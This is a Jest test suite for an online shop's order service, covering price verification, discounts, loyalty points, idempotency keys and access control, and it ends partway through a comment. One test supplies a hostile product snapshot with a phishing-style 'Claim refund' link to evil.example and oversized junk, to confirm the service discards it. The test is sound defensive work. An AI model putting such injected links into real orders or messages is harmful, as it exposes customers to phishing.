import {
  BadRequestException,
  ForbiddenException,
  NotFoundException,
  UnauthorizedException,
} from '@nestjs/common'
import { JwtService } from '@nestjs/jwt'
import { Test, TestingModule } from '@nestjs/testing'
import { DiscountType, OrderStatus, ProductStatus, Role, type User } from '@prisma/client'
import { Decimal } from '@prisma/client/runtime/library'
import {
  suite as $allureSuite,
  subSuite as $allureSubSuite,
  severity as $allureSeverity,
} from 'allure-js-commons'
import { DiscountsService } from '../discounts/discounts.service'
import { EmailService } from '../email/email.service'
import { LoyaltyService } from '../loyalty/loyalty.service'
import { PrismaService } from '../prisma/prisma.service'
import { CreateOrderDto } from './dto/create-order.dto'
import { INVALID_DISCOUNT_CODE_MESSAGE, OrdersCreateService } from './orders-create.service'
import { OrdersExportService } from './orders-export.service'
import { OrdersQueryService } from './orders-query.service'
import { OrdersStatusService } from './orders-status.service'
import { OrdersService } from './orders.service'

const mockShippingAddress = {
  fullName: 'Jane Doe',
  addressLine1: '123 Main St',
  city: 'New York',
  postalCode: '10001',
  country: 'US',
}

const mockOrderItem = {
  productId: 'prod-1',
  quantity: 2,
  price: 50,
  productSnapshot: { title: 'Silver Ring', slug: 'silver-ring' },
}

// #533: the service re-reads this through product.findMany and refuses to
// create the order if the client's prices disagree with these values.
const mockActiveProduct = {
  id: 'prod-1',
  price: new Decimal('50'),
  status: ProductStatus.ACTIVE,
  title: 'Silver Ring',
  slug: 'silver-ring',
  sku: 'SR-001',
  images: ['https://cdn.example/silver-ring-front.jpg', 'https://cdn.example/silver-ring-side.jpg'],
}

const mockCreatedOrder = {
  id: 'order-1',
  userId: null,
  status: OrderStatus.PENDING,
  subtotal: 100,
  shippingCost: 0,
  total: 100,
  shippingAddress: mockShippingAddress,
  source: 'web',
  items: [{ id: 'item-1', ...mockOrderItem, orderId: 'order-1' }],
  statusHistory: [
    { id: 'hist-1', orderId: 'order-1', fromStatus: null, toStatus: OrderStatus.PENDING },
  ],
  createdAt: new Date(),
  updatedAt: new Date(),
}

type TransactionCallback = (tx: typeof mockPrismaService) => Promise<unknown>

const mockPrismaService = {
  order: {
    create: jest.fn(),
    findMany: jest.fn(),
    count: jest.fn(),
    findUnique: jest.fn(),
    update: jest.fn(),
    updateMany: jest.fn().mockResolvedValue({ count: 1 }),
  },
  user: {
    update: jest.fn(),
  },
  loyaltyTransaction: {
    create: jest.fn(),
  },
  product: {
    findMany: jest.fn(),
  },
  discount: {
    updateMany: jest.fn().mockResolvedValue({ count: 1 }),
  },
  orderTerms: {
    create: jest.fn(),
    findUniqueOrThrow: jest.fn(),
  },
  $transaction: jest.fn(
    (callback: TransactionCallback): Promise<unknown> => callback(mockPrismaService),
  ),
}

const mockEmailService = {
  sendShippingNotification: jest.fn(),
  sendReviewRequest: jest.fn(),
  sendProductionStarted: jest.fn(),
}

const mockLoyaltyService = {
  getBalance: jest.fn().mockResolvedValue({ balance: 0 }),
  awardForDelivered: jest.fn().mockResolvedValue(0),
  reverseForCancellationOrRefund: jest.fn().mockResolvedValue(0),
  spendForCheckout: jest.fn().mockResolvedValue(undefined),
}

const mockDiscountsService = {
  applyOnOrderCreate: jest.fn(),
}

const mockJwtService = {
  sign: jest.fn().mockReturnValue('signed-order-token'),
  verify: jest.fn(),
}

beforeEach(async () => {
  if (!process.env.CI) return
  await $allureSuite('api/orders')
  await $allureSubSuite('orders.service')
  await $allureSeverity('normal')
})

describe('OrdersService', () => {
  let ordersService: OrdersService

  beforeEach(async () => {
    const module: TestingModule = await Test.createTestingModule({
      providers: [
        OrdersService,
        OrdersCreateService,
        OrdersQueryService,
        OrdersStatusService,
        OrdersExportService,
        { provide: PrismaService, useValue: mockPrismaService },
        { provide: EmailService, useValue: mockEmailService },
        { provide: LoyaltyService, useValue: mockLoyaltyService },
        { provide: DiscountsService, useValue: mockDiscountsService },
        { provide: JwtService, useValue: mockJwtService },
      ],
    }).compile()

    ordersService = module.get<OrdersService>(OrdersService)

    jest.clearAllMocks()
    // Default product mock matches mockOrderItem so legacy tests stay green;
    // price-mismatch cases override this with mockResolvedValueOnce.
    mockPrismaService.product.findMany.mockResolvedValue([mockActiveProduct])
  })

  // ── create ────────────────────────────────────────────────────────────────

  describe('create()', () => {
    it('creates an order with PENDING status and status history entry', async () => {
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      const createOrderDto: CreateOrderDto = {
        items: [mockOrderItem],
        shippingAddress: mockShippingAddress,
        subtotal: 100,
        shippingCost: 0,
        total: 100,
      }

      const order = (await ordersService.create(
        createOrderDto,
        null,
      )) as unknown as typeof mockCreatedOrder

      expect(order.status).toBe(OrderStatus.PENDING)
      expect(order.statusHistory).toHaveLength(1)
      expect(order.statusHistory[0]?.toStatus).toBe(OrderStatus.PENDING)
    })

    it('clamps loyaltyPointsToRedeem against balance and the 50% subtotal cap', async () => {
      mockLoyaltyService.getBalance.mockResolvedValueOnce({ balance: 10000 })
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      // subtotal $100 → 50% cap = 5000 points. Caller asked 8000; balance is 10000 → use 5000.
      const dto: CreateOrderDto = {
        items: [mockOrderItem],
        shippingAddress: mockShippingAddress,
        subtotal: 100,
        shippingCost: 0,
        total: 100,
        loyaltyPointsToRedeem: 8000,
      }

      await ordersService.create(dto, 'user-1')

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { loyaltyPointsUsed: number; total: number }
      }
      expect(callData.data.loyaltyPointsUsed).toBe(5000)
      // 5000 points = $50; standard shipping is free over $50 → total = 100 - 50 = 50
      expect(callData.data.total).toBe(50)
    })

    it('spends points via LoyaltyService when redeeming on a registered user', async () => {
      mockLoyaltyService.getBalance.mockResolvedValueOnce({ balance: 5000 })
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
          loyaltyPointsToRedeem: 2000,
        },
        'user-1',
      )

      expect(mockLoyaltyService.spendForCheckout).toHaveBeenCalledWith(expect.anything(), {
        userId: 'user-1',
        orderId: mockCreatedOrder.id,
        points: 2000,
      })
    })

    // ── discount codes (#347) ───────────────────────────────────────────────

    it('applies a valid discount code — persists snapshot and subtracts from total', async () => {
      mockDiscountsService.applyOnOrderCreate.mockResolvedValueOnce({
        code: 'WELCOME10',
        type: DiscountType.PERCENTAGE,
        discountAmountCents: 1000, // $10 off
      })
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
          discountCode: 'welcome10',
        },
        null,
      )

      expect(mockDiscountsService.applyOnOrderCreate).toHaveBeenCalledWith(expect.anything(), {
        code: 'welcome10',
        subtotalCents: 10000,
      })
      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: {
          total: number
          discountCode: string | null
          discountAmountCents: number | null
          discountType: DiscountType | null
        }
      }
      // 100 - 10 = 90
      expect(callData.data.total).toBe(90)
      expect(callData.data.discountCode).toBe('WELCOME10')
      expect(callData.data.discountAmountCents).toBe(1000)
      expect(callData.data.discountType).toBe(DiscountType.PERCENTAGE)
    })

    it('hides why a code failed so checkout is not a code-guessing oracle (#825)', async () => {
      mockDiscountsService.applyOnOrderCreate.mockRejectedValueOnce(
        new BadRequestException('Discount code "GUESS1" not found'),
      )

      await expect(
        ordersService.create(
          {
            items: [mockOrderItem],
            shippingAddress: mockShippingAddress,
            subtotal: 100,
            shippingCost: 0,
            total: 100,
            discountCode: 'GUESS1',
          },
          null,
        ),
      ).rejects.toThrow(INVALID_DISCOUNT_CODE_MESSAGE)
    })

    it('propagates BadRequestException from applyOnOrderCreate — no order is created', async () => {
      mockDiscountsService.applyOnOrderCreate.mockRejectedValueOnce(
        new BadRequestException('Discount code has expired'),
      )

      await expect(
        ordersService.create(
          {
            items: [mockOrderItem],
            shippingAddress: mockShippingAddress,
            subtotal: 100,
            shippingCost: 0,
            total: 100,
            discountCode: 'EXPIRED',
          },
          null,
        ),
      ).rejects.toThrow(BadRequestException)

      expect(mockPrismaService.order.create).not.toHaveBeenCalled()
    })

    it('leaves discount fields null when no code is provided', async () => {
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
      )

      expect(mockDiscountsService.applyOnOrderCreate).not.toHaveBeenCalled()
      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: {
          discountCode: string | null
          discountAmountCents: number | null
          discountType: DiscountType | null
        }
      }
      expect(callData.data.discountCode).toBeNull()
      expect(callData.data.discountAmountCents).toBeNull()
      expect(callData.data.discountType).toBeNull()
    })

    it('clamps discounted total to 0 when discountAmount exceeds the loyalty-adjusted total', async () => {
      mockDiscountsService.applyOnOrderCreate.mockResolvedValueOnce({
        code: 'BIGDEAL',
        type: DiscountType.FIXED_AMOUNT,
        discountAmountCents: 20000, // $200 off a $105 order
      })
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
          discountCode: 'BIGDEAL',
        },
        null,
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { total: number }
      }
      expect(callData.data.total).toBe(0)
    })

    // #538: loyalty + discount combined used to chain dollar-float subtraction
    // (Number((total - redemptionUsd).toFixed(2)), then again for the discount)
    // — values like 19.99 - 7.33 - 1.33 are exactly where IEEE-754 doubles
    // drift by a cent. Cents-integer arithmetic must not.
    it('combines loyalty redemption and a discount without float rounding drift', async () => {
      const oddCentsProduct = { ...mockActiveProduct, price: new Decimal('19.99') }
      mockPrismaService.product.findMany.mockResolvedValueOnce([oddCentsProduct])
      mockLoyaltyService.getBalance.mockResolvedValueOnce({ balance: 733 })
      mockDiscountsService.applyOnOrderCreate.mockResolvedValueOnce({
        code: 'ODD1',
        type: DiscountType.FIXED_AMOUNT,
        discountAmountCents: 133, // $1.33 off
      })
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [{ ...mockOrderItem, quantity: 1, price: 19.99 }],
          shippingAddress: mockShippingAddress,
          subtotal: 19.99,
          shippingCost: 5.99,
          total: 25.98,
          loyaltyPointsToRedeem: 733,
          discountCode: 'odd1',
        },
        'user-1',
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { total: number }
      }
      // 19.99 + 5.99 standard shipping - 7.33 (733 points) - 1.33 (discount) = 17.32 exactly
      expect(callData.data.total).toBe(17.32)
    })

    it('returns a signed accessToken alongside the order (guest confirmation-page reads)', async () => {
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      const result = (await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
      )) as { accessToken: string }

      expect(mockJwtService.sign).toHaveBeenCalledWith(
        { orderId: mockCreatedOrder.id, purpose: 'order-access' },
        { expiresIn: '30d' },
      )
      expect(result.accessToken).toBe('signed-order-token')
    })

    // ── Server-side price verification (#533) ────────────────────────────────

    it('rejects when a client-supplied item price undercuts the DB price', async () => {
      mockPrismaService.product.findMany.mockResolvedValueOnce([mockActiveProduct])

      await expect(
        ordersService.create(
          {
            items: [{ ...mockOrderItem, price: 1 }],
            shippingAddress: mockShippingAddress,
            subtotal: 2,
            shippingCost: 5,
            total: 7,
          },
          null,
        ),
      ).rejects.toThrow(BadRequestException)

      expect(mockPrismaService.order.create).not.toHaveBeenCalled()
    })

    it('rejects when a referenced product no longer exists', async () => {
      mockPrismaService.product.findMany.mockResolvedValueOnce([])

      await expect(
        ordersService.create(
          {
            items: [mockOrderItem],
            shippingAddress: mockShippingAddress,
            subtotal: 100,
            shippingCost: 0,
            total: 100,
          },
          null,
        ),
      ).rejects.toThrow(BadRequestException)

      expect(mockPrismaService.order.create).not.toHaveBeenCalled()
    })

    it('rejects when a referenced product is DRAFT/ARCHIVED', async () => {
      mockPrismaService.product.findMany.mockResolvedValueOnce([
        { ...mockActiveProduct, status: ProductStatus.ARCHIVED },
      ])

      await expect(
        ordersService.create(
          {
            items: [mockOrderItem],
            shippingAddress: mockShippingAddress,
            subtotal: 100,
            shippingCost: 0,
            total: 100,
          },
          null,
        ),
      ).rejects.toThrow(BadRequestException)
    })

    it('rejects when the client subtotal does not match sum(dbPrice * qty)', async () => {
      mockPrismaService.product.findMany.mockResolvedValueOnce([mockActiveProduct])

      await expect(
        ordersService.create(
          {
            items: [mockOrderItem],
            shippingAddress: mockShippingAddress,
            subtotal: 1, // lie — real subtotal is 100
            shippingCost: 5,
            total: 6,
          },
          null,
        ),
      ).rejects.toThrow(BadRequestException)
    })

    it('persists the DB price on the OrderItem snapshot even if the client sent a different one', async () => {
      // Client sent 49.99 but DB holds 50 — within the 1-cent rounding
      // tolerance, so the request is accepted; the item.price we persist
      // must come from the DB, not the client.
      mockPrismaService.product.findMany.mockResolvedValueOnce([mockActiveProduct])
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [{ ...mockOrderItem, price: 49.99 }],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { subtotal: number; items: { create: Array<{ price: unknown }> } }
      }
      expect(callData.data.subtotal).toBe(100)
      expect(callData.data.items.create[0]?.price).toBeInstanceOf(Decimal)
      expect((callData.data.items.create[0]?.price as Decimal).toNumber()).toBe(50)
    })

    it('builds the OrderItem snapshot from the product row and ignores the client snapshot (#762)', async () => {
      mockPrismaService.product.findMany.mockResolvedValueOnce([mockActiveProduct])
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)
      const hostileClientSnapshot = {
        title: '<a href="https://evil.example">Claim refund</a>',
        slug: 'x',
        image: 'https://evil.example/p.png',
        junk: 'x'.repeat(10_000),
      }

      await ordersService.create(
        {
          items: [{ ...mockOrderItem, productSnapshot: hostileClientSnapshot }],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { items: { create: Array<{ productSnapshot: unknown }> } }
      }
      expect(callData.data.items.create[0]?.productSnapshot).toEqual({
        title: 'Silver Ring',
        slug: 'silver-ring',
        sku: 'SR-001',
        image: 'https://cdn.example/silver-ring-front.jpg',
      })
    })

    // ── Gift note (#521) ─────────────────────────────────────────────────────

    it('persists trimmed orderNote on the Order when provided', async () => {
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
          orderNote: '  Happy birthday Mum!  ',
        },
        null,
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { orderNote: string | null }
      }
      expect(callData.data.orderNote).toBe('Happy birthday Mum!')
    })

    it('stores null when orderNote is empty or whitespace-only', async () => {
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
          orderNote: '   ',
        },
        null,
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { orderNote: string | null }
      }
      expect(callData.data.orderNote).toBeNull()
    })

    // ── Gift options (#474) ──────────────────────────────────────────────────

    it('persists isGiftWrapped and hideGiftPrices on the Order when provided', async () => {
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
          isGiftWrapped: true,
          hideGiftPrices: true,
        },
        null,
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { isGiftWrapped: boolean; hideGiftPrices: boolean }
      }
      expect(callData.data.isGiftWrapped).toBe(true)
      expect(callData.data.hideGiftPrices).toBe(true)
    })

    it('defaults isGiftWrapped and hideGiftPrices to false when omitted', async () => {
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { isGiftWrapped: boolean; hideGiftPrices: boolean }
      }
      expect(callData.data.isGiftWrapped).toBe(false)
      expect(callData.data.hideGiftPrices).toBe(false)
    })

    // ── Idempotency-Key (#543) ───────────────────────────────────────────────

    it('returns the existing order instead of creating when the key matches a prior row', async () => {
      const priorOrder = { ...mockCreatedOrder, id: 'order-prior' }
      mockPrismaService.order.findUnique.mockResolvedValueOnce(priorOrder)

      const result = (await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
        'client-uuid-1',
      )) as { id: string; accessToken: string }

      expect(mockPrismaService.order.findUnique).toHaveBeenCalledWith({
        where: { idempotencyKey: 'client-uuid-1' },
        include: { items: true, statusHistory: true },
      })
      expect(mockPrismaService.order.create).not.toHaveBeenCalled()
      expect(result.id).toBe('order-prior')
      expect(result.accessToken).toBe('signed-order-token')
    })

    it('rejects when the key is reused by a different user', async () => {
      const otherUsersOrder = { ...mockCreatedOrder, userId: 'original-owner' }
      mockPrismaService.order.findUnique.mockResolvedValueOnce(otherUsersOrder)

      await expect(
        ordersService.create(
          {
            items: [mockOrderItem],
            shippingAddress: mockShippingAddress,
            subtotal: 100,
            shippingCost: 0,
            total: 100,
          },
          'attacker-id',
          'stolen-key',
        ),
      ).rejects.toThrow(ForbiddenException)

      expect(mockPrismaService.order.create).not.toHaveBeenCalled()
    })

    it('rejects a guest replaying another guest order key with a different e-mail (#821)', async () => {
      const otherGuestOrder = { ...mockCreatedOrder, userId: null, guestEmail: 'buyer@example.com' }
      mockPrismaService.order.findUnique.mockResolvedValueOnce(otherGuestOrder)

      await expect(
        ordersService.create(
          {
            guestEmail: 'attacker@example.com',
            items: [mockOrderItem],
            shippingAddress: mockShippingAddress,
            subtotal: 100,
            shippingCost: 0,
            total: 100,
          },
          null,
          'leaked-guest-key',
        ),
      ).rejects.toThrow(ForbiddenException)
    })

    it('returns the guest order on a retry from the same e-mail, case-insensitively', async () => {
      const guestOrder = { ...mockCreatedOrder, userId: null, guestEmail: 'buyer@example.com' }
      mockPrismaService.order.findUnique.mockResolvedValueOnce(guestOrder)

      const result = (await ordersService.create(
        {
          guestEmail: 'Buyer@Example.com',
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
        'guest-retry-key',
      )) as { id: string }

      expect(result.id).toBe(guestOrder.id)
      expect(mockPrismaService.order.create).not.toHaveBeenCalled()
    })

    describe('shipping cost (#816)', () => {
      function buildOrderInput(overrides: Record<string, unknown>) {
        return {
          items: [{ ...mockOrderItem, quantity: 1, price: 19.99 }],
          shippingAddress: mockShippingAddress,
          subtotal: 19.99,
          ...overrides,
        } as unknown as CreateOrderDto
      }

      function readPersistedShippingAndTotal() {
        const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
          data: { shippingCost: number; total: number }
        }
        return callData.data
      }

      beforeEach(() => {
        const cheapProduct = { ...mockActiveProduct, price: new Decimal('19.99') }
        mockPrismaService.product.findMany.mockResolvedValueOnce([cheapProduct])
        mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)
      })

      it('rejects a zeroed shippingCost for express delivery', async () => {
        await expect(
          ordersService.create(
            buildOrderInput({ shippingMethod: 'express', shippingCost: 0, total: 19.99 }),
            null,
          ),
        ).rejects.toThrow(BadRequestException)
        expect(mockPrismaService.order.create).not.toHaveBeenCalled()
      })

      it('charges the server express rate when the client sends the matching amount', async () => {
        await ordersService.create(
          buildOrderInput({ shippingMethod: 'express', shippingCost: 12.99, total: 32.98 }),
          null,
        )
        expect(readPersistedShippingAndTotal()).toEqual(
          expect.objectContaining({ shippingCost: 12.99, total: 32.98 }),
        )
      })

      it('prices standard shipping when the client omits both method and amount', async () => {
        await ordersService.create(buildOrderInput({ total: 25.98 }), null)
        expect(readPersistedShippingAndTotal()).toEqual(
          expect.objectContaining({ shippingCost: 5.99, total: 25.98 }),
        )
      })

      it('rejects a total that leaves out the server shipping cost', async () => {
        await expect(
          ordersService.create(buildOrderInput({ shippingMethod: 'express', total: 19.99 }), null),
        ).rejects.toThrow(BadRequestException)
      })
    })

    it('persists the Idempotency-Key on the new order row', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(null)
      mockPrismaService.order.create.mockResolvedValue(mockCreatedOrder)

      await ordersService.create(
        {
          items: [mockOrderItem],
          shippingAddress: mockShippingAddress,
          subtotal: 100,
          shippingCost: 0,
          total: 100,
        },
        null,
        'client-uuid-2',
      )

      const callData = mockPrismaService.order.create.mock.calls[0]?.[0] as {
        data: { idempotencyKey: string | null }
      }
      expect(callData.data.idempotencyKey).toBe('client-uuid-2')
    })
  })

  // ── findOneByIdForCaller (#392) ───────────────────────────────────────────

  describe('findOneByIdForCaller()', () => {
    const ownedOrder = { ...mockCreatedOrder, userId: 'owner-id' }
    const owner = { id: 'owner-id', role: Role.USER } as User
    const otherUser = { id: 'someone-else', role: Role.USER } as User
    const admin = { id: 'admin-id', role: Role.ADMIN } as User

    it('returns the order when the caller owns it', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(ownedOrder)
      const result = await ordersService.findOneByIdForCaller('order-1', owner, null)
      expect(result).toEqual(ownedOrder)
    })

    it('returns the order for an admin caller regardless of ownership', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(ownedOrder)
      const result = await ordersService.findOneByIdForCaller('order-1', admin, null)
      expect(result).toEqual(ownedOrder)
    })

    it('throws ForbiddenException when a signed-in caller is not owner or admin', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(ownedOrder)
      await expect(
        ordersService.findOneByIdForCaller('order-1', otherUser, null),
      ).rejects.toBeInstanceOf(ForbiddenException)
    })

    it('throws UnauthorizedException when anonymous and no token is presented', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(ownedOrder)
      await expect(
        ordersService.findOneByIdForCaller('order-1', null, null),
      ).rejects.toBeInstanceOf(UnauthorizedException)
    })

    it('returns the order when the guest presents a valid order-access token', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(mockCreatedOrder)
      mockJwtService.verify.mockReturnValueOnce({ orderId: 'order-1', purpose: 'order-access' })

      const result = await ordersService.findOneByIdForCaller('order-1', null, 'valid-token')

      expect(result).toEqual(mockCreatedOrder)
    })

    it('throws UnauthorizedException when the token is expired or malformed', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(mockCreatedOrder)
      mockJwtService.verify.mockImplementationOnce(() => {
        throw new Error('jwt expired')
      })
      await expect(
        ordersService.findOneByIdForCaller('order-1', null, 'expired-token'),
      ).rejects.toBeInstanceOf(UnauthorizedException)
    })

    it('throws UnauthorizedException when the token was issued for a different order', async () => {
      mockPrismaService.order.findUnique.mockResolvedValueOnce(mockCreatedOrder)
      mockJwtService.verify.mockReturnValueOnce({
        orderId: 'other-order',
        purpose: 'order-access',
      })
      await expect(
        ordersService.findOneByIdForCaller('order-1', null, 'wrong-order-token'),
      ).rejects.toBeInstanceOf(UnauthorizedException)
    })
  })

  // ── findAll ───────────────────────────────────────────────────────────────

  describe('findAll()', () => {
    it('returns paginated orders with meta', async () => {
      mockPrismaService.order.findMany.mockResolvedValue([mockCreatedOrder])
      mockPrismaService.order.count.mockResolvedValue(1)

      const result = await ordersService.findAll({ page: 1, limit: 20 })

      expect(result.data).toHaveLength(1)
      expect(result.meta.totalCount).toBe(1)
      expect(result.meta.totalPages).toBe(1)
    })

    it('filters by status when status query param is provided', async () => {
      mockPrismaService.order.findMany.mockResolvedValue([])
      mockPrismaService.order.count.mockResolvedValue(0)

      await ordersService.findAll({ status: OrderStatus.PAID })

      expect(mockPrismaService.order.findMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: expect.objectContaining({ status: OrderStatus.PAID }),
        }),
      )
    })
  })

  // ── findUserOrders ────────────────────────────────────────────────────────

  describe('findUserOrders()', () => {
    it('returns orders for the given userId, newest first, with items', async () => {
      mockPrismaService.order.findMany.mockResolvedValue([mockCreatedOrder])

      const orders = await ordersService.findUserOrders('user-1')

      expect(mockPrismaService.order.findMany).toHaveBeenCalledWith({
        where: { userId: 'user-1' },
        // #526: product.productionDays powers the account "Arriving by" estimate.
        include: { items: { include: { product: { select: { productionDays: true } } } } },
        orderBy: { createdAt: 'desc' },
      })
      expect(orders).toEqual([mockCreatedOrder])
    })

    it('returns empty array when user has no orders', async () => {
      mockPrismaService.order.findMany.mockResolvedValue([])

      const orders = await ordersService.findUserOrders('user-with-no-orders')

      expect(orders).toEqual([])
    })
  })

  // ── findOneById ───────────────────────────────────────────────────────────

  describe('findOneById()', () => {
    it('returns the order when found', async () => {
      mockPrismaService.order.findUnique.mockResolvedValue(mockCreatedOrder)

      const order = await ordersService.findOneById('order-1')

      expect(order.id).toBe('order-1')
    })

    it('throws NotFoundException when order does not exist', async () => {
      mockPrismaService.order.findUnique.mockResolvedValue(null)

      await expect(ordersService.findOneById('non-existent')).rejects.toThrow(NotFoundException)
    })
  })

  // ── updateStatus ──────────────────────────────────────────────────────────

  describe('updateStatus()', () => {
    it('updates status when the transition is valid', async () => {
      const paidOrder = { ...mockCreatedOrder, status: OrderStatus.PAID }
      mockPrismaService.order.findUnique.mockResolvedValue(paidOrder)
      mockPrismaService.order.update.mockResolvedValue({
        ...paidOrder,
        status: OrderStatus.PROCESSING,
      })

      const updatedOrder = await ordersService.updateStatus('order-1', {
        status: OrderStatus.PROCESSING,
      })

      expect(updatedOrder.status).toBe(OrderStatus.PROCESSING)
    })

    it('throws BadRequestException when the transition is invalid', async () => {
      const shippedOrder = { ...mockCreatedOrder, status: OrderStatus.SHIPPED }
      mockPrismaService.order.findUnique.mockResolvedValue(shippedOrder)

      // SHIPPED → PAID is not an allowed transition
      await expect(
        ordersService.updateStatus('order-1', { status: OrderStatus.PAID }),
      ).rejects.toThrow(BadRequestException)
    })

    it('does not call prisma.update when the transition is invalid', async () => {
      const pendingOrder = { ...mockCreatedOrder, status: OrderStatus.PENDING }
      mockPrismaService.order.findUnique.mockResolvedValue(pendingOrder)

      try {
        await ordersService.updateStatus('order-1', { status: OrderStatus.DELIVERED })
      } catch {
        // expected
      }

      expect(mockPrismaService.order.update).not.toHaveBeenCalled()
    })

    it('gives the discount use back when the admin cancels an unpaid order (#825)', async () => {
      const pendingOrderWithCode = {
        ...mockCreatedOrder,
        status: OrderStatus.PENDING,
        discountCode: 'SPRING10',
      }
      mockPrismaService.order.findUnique.mockResolvedValue(pendingOrderWithCode)
      mockPrismaService.order.update.mockResolvedValue({
        ...pendingOrderWithCode,
        status: OrderStatus.CANCELLED,
      })

      await ordersService.updateStatus('order-1', { status: OrderStatus.CANCELLED })

      expect(mockPrismaService.discount.updateMany).toHaveBeenCalledWith({
        where: { code: 'SPRING10', usageCount: { gt: 0 } },
        data: { usageCount: { decrement: 1 } },
      })
    })

    it('returns spent loyalty points when the admin cancels an unpaid order (#831)', async () => {
      const pendingOrderWithPoints = {
        ...mockCreatedOrder,
        status: OrderStatus.PENDING,
        userId: 'user-loyal',
        loyaltyPointsUsed: 1000,
      }
      mockPrismaService.order.findUnique.mockResolvedValue(pendingOrderWithPoints)
      mockPrismaService.order.update.mockResolvedValue({
        ...pendingOrderWithPoints,
        status: OrderStatus.CANCELLED,
      })

      await ordersService.updateStatus('order-1', { status: OrderStatus.CANCELLED })

      expect(mockPrismaService.user.update).toHaveBeenCalledWith({
        where: { id: 'user-loyal' },
        data: { loyaltyBalance: { increment: 1000 } },
      })
    })

    it('keeps spent loyalty points when the admin cancels a paid order (#831)', async () => {
      const paidOrderWithPoints = {
        ...mockCreatedOrder,
        status: OrderStatus.PAID,
        userId: 'user-loyal',
        loyaltyPointsUsed: 1000,
      }
      mockPrismaService.order.findUnique.mockResolvedValue(paidOrderWithPoints)
      mockPrismaService.order.update.mockResolvedValue({
        ...paidOrderWithPoints,
        status: OrderStatus.CANCELLED,
      })

      await ordersService.updateStatus('order-1', { status: OrderStatus.CANCELLED })

      expect(mockPrismaService.user.update).not.toHaveBeenCalled()
    })

    it('sends shipping notification email when transitioning to SHIPPED with guest email', async () => {
      // Valid path: PROCESSING → SHIPPED
      const processingOrder = {
        ...mockCreatedOrder,
        status: OrderStatus.PROCESSING,
        guestEmail: 'guest@example.com',
      }
      const shippedOrder = { ...processingOrder, status: OrderStatus.SHIPPED }
      mockPrismaService.order.findUnique.mockResolvedValue(processingOrder)
      mockPrismaService.order.update.mockResolvedValue(shippedOrder)

      await ordersService.updateStatus('order-1', {
        status: OrderStatus.SHIPPED,
        trackingNumber: 'TRK123456',
      })

      expect(mockEmailService.sendShippingNotification).toHaveBeenCalledWith(
        expect.objectContaining({
          recipientEmail: 'guest@example.com',
          orderId: 'order-1',
          trackingNumber: 'TRK123456',
          orderAccessToken: 'signed-order-token',
        }),
      )
    })

    // #477: the SHIPPED PATCH that fires the email must also persist the
